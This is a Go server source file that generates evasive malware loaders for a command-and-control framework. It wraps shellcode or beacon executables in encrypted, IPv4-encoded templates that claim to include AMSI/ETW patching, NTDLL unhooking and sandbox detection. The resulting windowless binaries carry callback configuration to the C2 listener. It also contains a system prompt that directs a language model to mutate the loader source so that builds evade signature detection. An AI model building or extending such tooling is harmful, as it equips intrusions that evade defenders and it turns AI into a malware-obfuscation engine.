package server

// evasion.go — evasion loader generation: goc2 donut PIC shellcode → technique loader template
// (fresh random DoubleXOR key + IPv4 encoding injection on every generation) → server-side go cross-compile →
// evasive Windows EXE. Templates ported from two of the six-technique combinations in E:\AI\result:
//   technique1 (classic): VA+CreateThread + Hell's Gate + DoubleXOR + IPv4
//     + ETW/AMSI Patch + NTDLL unhooking + sandbox detection
//   technique3 (strong evasion): + VEH protection + sleep obfuscation + deep 5-layer sandbox detection + behavioural delay
// For authorized penetration testing only.

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"encoding/json"
	"embed"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"
)

//go:embed evasion/templates
var evasionTemplates embed.FS

// evasionTechniques maps technique id → template path + display name.
var evasionTechniques = map[string]struct{ Path, Label, PayloadFormat string }{
	// Drop-and-execute type: embeds a complete beacon EXE (trailer carries the config, so it calls back as soon as it runs) — donut
	// loading a Go PE in memory is unreliable (the Go runtime cannot start inside the donut loader); this type is the most stable.
	"t0_drop":    {"evasion/templates/technique0/loader.go", "Stable: embedded encrypted beacon→decrypt to a random name in the temp dir→execute (most reliable callback)", "amd64_exe"},
	"t1_classic": {"evasion/templates/technique1/loader.go", "Classic: HellsGate+DoubleXOR+IPv4+ETW/AMSI patch+NTDLL unhooking", "shellcode"},
	"t3_sleep":   {"evasion/templates/technique3/loader.go", "Strong evasion: +VEH protection+sleep obfuscation+deep sandbox detection+behavioural delay", "amd64_exe"},
}

// formatBuildTarget maps payload format → GOOS/GOARCH/output extension.
// Linux formats compile a native Linux loader; Windows formats use the existing technique templates.
var formatBuildTarget = map[string]struct {
	GOOS   string
	GOARCH string
	Ext    string
}{
	"linux_elf":  {GOOS: "linux", GOARCH: "amd64", Ext: ""},
	"linux_bin":  {GOOS: "linux", GOARCH: "amd64", Ext: ""},
	"windows_pe": {GOOS: "windows", GOARCH: "amd64", Ext: ".exe"},
	"bin":        {GOOS: "windows", GOARCH: "amd64", Ext: ".exe"},
	"amd64_exe":  {GOOS: "windows", GOARCH: "amd64", Ext: ".exe"},
}

// POST /api/tools/c2/loader-generate — one-click evasive loader generation.
// Request: {listener_id, technique(t1_classic|t3_sleep), server?}
// Flow: goc2 /generate(shellcode→donut PIC) → template render (random keys) → go cross-compile.
func (s *Server) c2LoaderGenerateAPI(w http.ResponseWriter, r *http.Request) {
	var b struct {
		ListenerID any    `json:"listener_id"` // frontend may send a number or string
		Technique  string `json:"technique"`
		Format     string `json:"format"`      // payload format: linux_elf, linux_bin, windows_pe, bin, amd64_exe
		Server     string `json:"server"`      // optional: callback address override
		AIPoly     bool   `json:"ai_poly"`     // AI source-level polymorphic mutation (LLM semantics-preserving rewrite + compile verification)
		LLMProfile int64  `json:"llm_profile"`
	}
	if err := decodeJSON(w, r, &b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	listenerID, ok := b.ListenerID.(string)
	if !ok {
		switch v := b.ListenerID.(type) {
		case float64:
			listenerID = strconv.FormatFloat(v, 'f', -1, 64)
		case json.Number:
			listenerID = v.String()
		case nil:
			listenerID = ""
		default:
			listenerID = fmt.Sprintf("%v", v)
		}
	}
	if strings.TrimSpace(listenerID) == "" {
		writeErr(w, 400, "listener_id is required")
		return
	}
	tech, ok := evasionTechniques[b.Technique]
	if !ok {
		writeErr(w, 400, "invalid technique (supported: t1_classic / t3_sleep)")
		return
	}
	// Validate format and select build target (GOOS/GOARCH/extension).
	formatKey := strings.TrimSpace(b.Format)
	if formatKey == "" {
		formatKey = "windows_pe" // backward-compatible default
	}
	tgt, ok := formatBuildTarget[formatKey]
	if !ok {
		writeErr(w, 400, "invalid format (supported: linux_elf, linux_bin, windows_pe, bin, amd64_exe)")
		return
	}
	// Linux targets use the generic Linux loader template; Windows targets keep the technique-specific template.
	tplPath := tech.Path
	if tgt.GOOS == "linux" {
		tplPath = "evasion/templates/linux/loader.go"
	}
	// ① donut PIC shellcode + listener info (trailer cfg built here — donut only loads the PE section,
	// so a trailer at the end of the base image is lost; at runtime the loader appends the config to its own file end for the beacon to read)
	lis := s.listenerInfo(listenerID)
	// Callback address priority: user-specified > request Host (the address the user reached the platform on, reachable from the physical host) >
	// listener bind address. The listener host is often 0.0.0.0 (a bind address, not a callback address) —
	// unreachable from the physical host or outside the container, so never use it.
	server := strings.TrimSpace(b.Server)
	if server == "" {
		if h := strings.SplitN(r.Host, ":", 2)[0]; h != "" && h != "0.0.0.0" {
			server = h
		} else if lis != nil {
			if lh, _ := lis["host"].(string); lh != "" && lh != "0.0.0.0" {
				server = lh
			}
		}
	}
	if server != "" && lis != nil {
		// Already carries a port (explicit host:port override) — do not append again, or it produces ip:port:port
		if _, _, err := net.SplitHostPort(server); err != nil {
			server = fmt.Sprintf("%s:%v", server, lis["port"])
		}
	}
	// When server is empty the goc2 shellcode chain derives it from the request Host (existing logic), but the trailer JSON
	// needs an explicit value — fall back to the request Host
	if server == "" {
		server = r.Host
	}
	pic, _, err := c2Client().GeneratePayload(r.Context(), listenerID, b.Format, server)
	if err != nil {
		writeErr(w, 502, "goc2 payload generation failed: "+err.Error())
		return
	}
	enc := "aes"
	if lis != nil {
		if e, _ := lis["encoder"].(string); e != "" {
			enc = e
		}
	}
	trailerJSON := fmt.Sprintf(`{"server":%q,"listener":%q,"protocol":%q,"password":%q,"encrypt":%q,"interval":2,"jitter":0.2}`,
		server, listenerID, lisProtocol(lis), lisPassword(lis), enc)
	// ② template render (random keys + IPv4 encoding + trailer/drop-name injection)
	src, err := renderEvasionLoader(tplPath, pic, trailerJSON)
	if err != nil {
		writeErr(w, 500, "template render failed: "+err.Error())
		return
	}
	// Randomized drop name: t0/t3 both drop and execute — a fixed name beacon.exe would be locked by the beacon process
	// left over from the previous run (a running exe cannot be overwritten on Windows) → every later run fails silently.
	// t1 (pure shellcode injection) has no such literal, so the ReplaceAll is a harmless no-op.
	src = strings.ReplaceAll(src, "beacon.exe", randDropName())
	// ③' AI source-level polymorphic mutation (optional): LLM semantics-preserving rewrite → compile verification → retry once on failure
	aiApplied := false
	if b.AIPoly {
		const aiSys = `You are a source-mutation engine for Go evasive loader code. Take the Go source [skeleton] supplied by the user (the _ipv4Data data block has already been removed and replaced with the placeholder var _ipv4Data = []string{ /*DATA*/ }) and apply a [semantics-preserving] evasive mutation so that each compiled artifact carries no stable code signature. Rules:
1. Rename every custom identifier (variable/function/type) to a semantically meaningless random name (keep the length similar).
2. Apply equivalent control-flow transforms: swap and invert if/else, rewrite for loops, insert a small amount of side-effect-free dead code.
3. Turn string literals into runtime concatenation/byte-slice conversion (the final value must not change; in particular API names and DLL names must stay byte-for-byte equivalent).
4. Reorder function definitions and add one harmless function that is never called.
5. [Keep exactly as-is, not a single byte changed]: the package/import list; the line containing GOKEEP_DATA_PLACEHOLDER_UNTOUCHED (this is the data placeholder and must stay verbatim in the output exactly once — never rename/delete/move/split it); all Windows API names/DLL names character by character; the way main references _ipv4Data.
6. Output a single [complete, compilable] Go source file with no explanation and no fences.`
		// Data block removed: the LLM only sees the code skeleton (~15KB); _ipv4Data (tens of MB) never enters the context
		reData := regexp.MustCompile(`(?s)(var _ipv4Data = \[\]string\{).*?(\n\})`)
		m := reData.FindStringSubmatchIndex(src)
		if m == nil {
			log.Printf("[evasion] AI mutation: _ipv4Data block not located, skipping")
		} else {
			dataBlock := src[m[0]:m[1]] // original data block (var line … closing }), used to splice it back
			// Remove the data block: the skeleton has no declaration (the LLM would delete the sentinel — observed qwen flash is unreliable),
			// but it always keeps the _ipv4Data reference in main; when splicing back, insert the declaration before func main().
			skeleton := src[:m[0]] + src[m[1]:]
			log.Printf("[evasion] AI skeleton %d bytes (data block removed)", len(skeleton))
			for attempt := 1; attempt <= 2 && !aiApplied; attempt++ {
				mutated, err := s.llmGenerate(r.Context(), b.LLMProfile, aiSys, skeleton, 8000)
				if err != nil {
					log.Printf("[evasion] AI mutation attempt %d generation failed: %v", attempt, err)
					break
				}
				// Splice the data block back: replace the placeholder line with the full data
				// Cleanup: cut from the package declaration line onwards (the LLM occasionally prepends noise)
				if pi := strings.Index(mutated, "package main"); pi > 0 {
					mutated = mutated[pi:]
				}
				if len(strings.TrimSpace(mutated)) == 0 {
					log.Printf("[evasion] AI mutation attempt %d returned empty content (rate limit/quota/content filter), retrying", attempt)
					continue
				}
				if strings.Count(mutated, "_ipv4Data") < 1 {
					// Debug: persist the LLM output and the expected skeleton to diagnose how the placeholder was lost
					_ = os.WriteFile(filepath.Join(workRoot, "evasion-build", fmt.Sprintf("ai_mut_%d.log", attempt)), []byte(mutated), 0o644)
					_ = os.WriteFile(filepath.Join(workRoot, "evasion-build", fmt.Sprintf("ai_sk_%d.log", attempt)), []byte(skeleton), 0o644)
					log.Printf("[evasion] AI mutation attempt %d product failed validation (placeholder lost/duplicated), returned %d bytes, persisted for diagnosis", attempt, len(mutated))
					continue
				}
				// Data block declaration fallback: the LLM occasionally deletes the declaration too (observed on 3KB skeleton batches) —
				// reference present but declaration missing → add a minimal empty declaration (the splice below replaces it wholesale)
				if !strings.Contains(mutated, "var _ipv4Data") {
					mutated = strings.Replace(mutated, "func main()", 
						"var _ipv4Data = []string{}\n\nfunc main()", 1)
				}
				// Insert the data block declaration before func main() (the LLM keeps the reference but not the declaration — observed consistently)
				insAt := strings.Index(mutated, "func main()")
				if insAt < 0 {
					log.Printf("[evasion] AI mutation attempt %d product has no func main(), discarding", attempt)
					continue
				}
					// Splice back (v3): delete the _ipv4Data declaration in any shape (single line/multi-line/with the DATA placeholder —
					// the old regex only matched the multi-line anchor, and a silent mismatch on a single-line placeholder once produced a 1.7MB empty skeleton), then insert the original data block before func main().
				reDeclAny := regexp.MustCompile(`(?s)var _ipv4Data = \[\]string\{[^}]*\}`)
				stripped := reDeclAny.ReplaceAllString(mutated, "")
				ins2 := strings.Index(stripped, "func main()")
				if ins2 < 0 {
					log.Printf("[evasion] AI mutation attempt %d splice failed (no main after stripping the declaration)", attempt)
					continue
				}
				mut := stripped[:ins2] + dataBlock + "\n" + stripped[ins2:]
				if len(mut) < len(dataBlock) || strings.Count(mut, "var _ipv4Data") != 1 {
					log.Printf("[evasion] AI mutation attempt %d splice failed (mut=%d data=%d)", attempt, len(mut), len(dataBlock))
					continue
				}
				if !aiMutationSane(mut) {
					log.Printf("[evasion] AI mutation attempt %d product failed validation (key anchor missing), retrying", attempt)
					continue
				}
				if _, err := buildEvasionLoader(r.Context(), mut, tgt.GOOS, tgt.GOARCH); err != nil {
					log.Printf("[evasion] AI mutation attempt %d compile failed, retrying: %.120v", attempt, err)
					continue
				}
				src = mut
				aiApplied = true
			}
		}
		if !aiApplied {
			log.Printf("[evasion] AI mutation unsuccessful, falling back to the deterministic template (keys are still random)")
		}
	}
	// ③ cross-compile (target GOOS/GOARCH from format)
	exe, err := buildEvasionLoader(r.Context(), src, tgt.GOOS, tgt.GOARCH)
	if err != nil {
		writeErr(w, 500, "compile failed: "+err.Error())
		return
	}
	name := fmt.Sprintf("loader_%s_%d%s", b.Technique, time.Now().Unix(), tgt.Ext)
	// Persist for the direct download link + direct link header
	_ = s.saveC2Payload(name, exe)
	w.Header().Set("X-Download-Url", "/api/tools/c2/download/"+name)
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, name))
	if b.AIPoly {
		w.Header().Set("X-AI-Polymorphic", fmt.Sprintf("%v", aiApplied)) // true=AI-mutated build
	}
	_, _ = w.Write(exe)
}

// aiMutationSane basic anchor validation of an AI-mutated product (guards against the LLM dropping key structure).
func aiMutationSane(src string) bool {
	if len(src) < 2000 {
		return false
	}
	// Only validate functional anchors: main and the data source reference (_ipv4Data — the spliced-back data block declaration depends on it).
	// _xorKey1/2 are internal template names; the LLM renaming them is expected mutation (compile verification is the correctness backstop).
	for _, anchor := range []string{"func main()", "_ipv4Data"} {
		if !strings.Contains(src, anchor) {
			return false
		}
	}
	// t0 has a tail-trim anchor; other techniques are allowed without one
	if strings.Count(src, "func ") < 4 { // several functions should still remain after mutation
		return false
	}
	return true
}

// renderEvasionLoader injects the PIC shellcode into the loader template:
// pad → random k1/k2 (32B) → XOR k1 → XOR k2 → encode 4 bytes at a time as IPv4 →
// replace the template's _ipv4Data block and the two key lines. The decode side (doubleXOR in the template, k2 then k1)
// is symmetric with the encoding.
func renderEvasionLoader(tplPath string, pic []byte, trailerJSON string) (string, error) {
	raw, err := evasionTemplates.ReadFile(tplPath)
	if err != nil {
		return "", err
	}
	src := string(raw)
	if len(src) < 200 || !strings.Contains(src, "var _ipv4Data") {
		return "", fmt.Errorf("abnormal template (missing _ipv4Data)")
	}
	// Pad to a multiple of 4 (0x90 at the tail). donut PIC self-terminates so it is harmless; for a full t0 EXE the
	// trailer is at the end — the loader trims it via _padTail after decoding (see the template).
	padTail := (4 - len(pic)%4) % 4
	for i := 0; i < padTail; i++ {
		pic = append(pic, 0x90)
	}
	k1 := make([]byte, 32)
	k2 := make([]byte, 32)
	if _, err := rand.Read(k1); err != nil {
		return "", err
	}
	if _, err := rand.Read(k2); err != nil {
		return "", err
	}
	// Encoding: enc = pic ^ k2 ^ k1 (symmetric with the template's doubleXOR decode order)
	enc := make([]byte, len(pic))
	for i, b := range pic {
		enc[i] = b ^ k2[i%32] ^ k1[i%32]
	}
	// IPv4 string block (4 bytes/entry, little-endian original order — the template's Sscanf writes them back in order of appearance)
	var sb strings.Builder
	sb.WriteString("var _ipv4Data = []string{\n")
	for i := 0; i < len(enc); i += 4 {
		sb.WriteString(fmt.Sprintf("\t\"%d.%d.%d.%d\",", enc[i], enc[i+1], enc[i+2], enc[i+3]))
		if (i/4)%4 == 3 {
			sb.WriteString("\n")
		} else {
			sb.WriteString(" ")
		}
	}
	sb.WriteString("\n}")
	// Replace the _ipv4Data block (up to the balanced closing brace)
	reData := regexp.MustCompile(`(?s)var _ipv4Data = \[\]string\{.*?\n\}`)
	if !reData.MatchString(src) {
		return "", fmt.Errorf("failed to locate the template's _ipv4Data block")
	}
	src = reData.ReplaceAllString(src, strings.ReplaceAll(sb.String(), "$", "$$"))
	// Replace the two key lines
	src = replaceVarBytes(src, "_xorKey1", k1)
	src = replaceVarBytes(src, "_xorKey2", k2)
	// Pad-length injection (used by t0 for tail trimming; t1/t3 templates ignore this variable, which is harmless)
	src = strings.Replace(src, "var _padTail = 0", "var _padTail = "+fmt.Sprint(padTail), 1)
	// Inject the trailer config:
	//   t0 (drop type): writes _trailerJSON (passed to the child process via the GOC2_CFG_JSON environment variable)
	//   t1/t3 (shellcode type): writes the __TRAILER_JSON__ placeholder (the loader appends the trailer itself)
	tj := strings.TrimSpace(trailerJSON)
	if tj == "" {
		tj = "{}"
	}
	esc := strings.ReplaceAll(strings.ReplaceAll(tj, `\`, `\\`), `"`, `\"`)
	src = strings.ReplaceAll(src, "__TRAILER_JSON__", esc)
	src = strings.ReplaceAll(src, `[]byte("{}")`, "`"+esc+"`")
	return src, nil
}

// randDropName random drop filename (8-12 lowercase alphanumerics + .exe).
func randDropName() string {
	const cs = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 10)
	_, _ = rand.Read(b)
	for i := range b {
		b[i] = cs[int(b[i])%len(cs)]
	}
	return string(b) + ".exe"
}

// replaceVarBytes replaces the single line `var <name> = []byte{...}` with new random bytes.
func replaceVarBytes(src, name string, key []byte) string {
	hexs := make([]string, len(key))
	for i, b := range key {
		hexs[i] = fmt.Sprintf("0x%02x", b)
	}
	repl := fmt.Sprintf("var %s = []byte{%s}", name, strings.Join(hexs, ", "))
	re := regexp.MustCompile(`(?s)var ` + name + ` = \[\]byte\{.*?\}`)
	return re.ReplaceAllString(src, repl)
}

// ---- build (VM local go toolchain; PATH prefixed with /usr/local/go/bin) ----

// goBinForBuild absolute path of the go toolchain (exec.Command locates binaries via the current process PATH).
func goBinForBuild() string {
	if _, err := os.Stat("/usr/local/go/bin/go"); err == nil {
		return "/usr/local/go/bin/go"
	}
	if p, err := exec.LookPath("go"); err == nil {
		return p
	}
	return "go"
}

// listenerInfo fetches a single listener's info from goc2 (for assembling the trailer cfg).
func (s *Server) listenerInfo(id string) map[string]any {
	lst, err := c2Client().ListListeners(context.Background())
	if err != nil {
		return nil
	}
	for _, l := range lst {
		if m, ok := l.(map[string]any); ok {
			if v, _ := m["id"].(string); v == id {
				return m
			}
		}
	}
	return nil
}

func lisProtocol(m map[string]any) string {
	if m == nil {
		return "http"
	}
	v, _ := m["protocol"].(string)
	if v == "" {
		v = "http"
	}
	return v
}

func lisPassword(m map[string]any) string {
	if m == nil {
		return ""
	}
	v, _ := m["password"].(string)
	return v
}

var evasionBuildMu sync.Mutex

// buildEvasionLoader compiles loader.go in the persistent build dir → target GOOS/GOARCH binary.
// The build dir initializes go.mod on first use and warms the module cache (goproxy.cn).
func buildEvasionLoader(ctx context.Context, loaderSrc string, goos, goarch string) ([]byte, error) {
	evasionBuildMu.Lock()
	defer evasionBuildMu.Unlock()

	dir := filepath.Join(workRoot, "evasion-build")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return nil, err
	}
	if _, err := os.Stat(filepath.Join(dir, "go.mod")); err != nil {
		if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte("module loader\n\ngo 1.24\n\nrequire golang.org/x/sys v0.31.0\n"), 0o644); err != nil {
			return nil, err
		}
	}
	if err := os.WriteFile(filepath.Join(dir, "loader.go"), []byte(loaderSrc), 0o644); err != nil {
		return nil, err
	}
	outExt := ".exe"
	if goos != "windows" {
		outExt = ""
	}
	out := filepath.Join(dir, "loader"+outExt)

	// go.sum generation (first time / after dependency changes; seconds once the module cache is warm)
	if _, serr := os.Stat(filepath.Join(dir, "go.sum")); serr != nil {
		tc, tcancel := context.WithTimeout(ctx, 3*time.Minute)
		tcmd := exec.CommandContext(tc, goBinForBuild(), "mod", "tidy")
		tcmd.Dir = dir
		tcmd.Env = append(os.Environ(), "GOPROXY=https://goproxy.cn,direct", "GOTOOLCHAIN=local", "GO111MODULE=on", "PATH=/usr/local/go/bin:"+os.Getenv("PATH"))
		tout, terr := tcmd.CombinedOutput()
		tcancel()
		if terr != nil {
			return nil, fmt.Errorf("go mod tidy failed: %v: %s", terr, string(tout))
		}
	}

	c, cancel := context.WithTimeout(ctx, 8*time.Minute)
	defer cancel()
	env := append(os.Environ(),
		"PATH=/usr/local/go/bin:"+os.Getenv("PATH"),
		"GOOS="+goos, "GOARCH="+goarch, "CGO_ENABLED=0",
		"GOPROXY=https://goproxy.cn,direct", "GOTOOLCHAIN=local", "GO111MODULE=on",
	)
	// exec.Command locates the binary via the current process PATH (cmd.Env does not affect LookPath) — absolute path preferred.
	goBin := "/usr/local/go/bin/go"
	if _, serr := os.Stat(goBin); serr != nil {
		if p, lerr := exec.LookPath("go"); lerr == nil {
			goBin = p
		}
	}
	buildArgs := []string{"build", "-trimpath", "-ldflags", "-s -w", "-buildvcs=false", "-o", out, "."}
	if goos == "windows" {
		// -H windowsgui: the loader has no console — a console subsystem would flash a black box on double-click (matching CS/vshell's windowless experience)
		buildArgs = []string{"build", "-trimpath", "-ldflags", "-s -w -H windowsgui", "-buildvcs=false", "-o", out, "."}
	}
	cmd := exec.CommandContext(c, goBin, buildArgs...)
	cmd.Env = env
	cmd.Dir = dir
	if out_, err := cmd.CombinedOutput(); err != nil {
		tail := string(out_)
		if len(tail) > 600 {
			tail = tail[len(tail)-600:]
		}
		return nil, fmt.Errorf("%v: %s", err, tail)
	}
	return os.ReadFile(out)
}

// decodeJSON reuses the global decode.
func decodeJSON(w http.ResponseWriter, r *http.Request, v any) error { return decode(w, r, v) }

// Keep the binary reference (reserved for big-endian handling in the pad logic).
var _ = binary.BigEndian
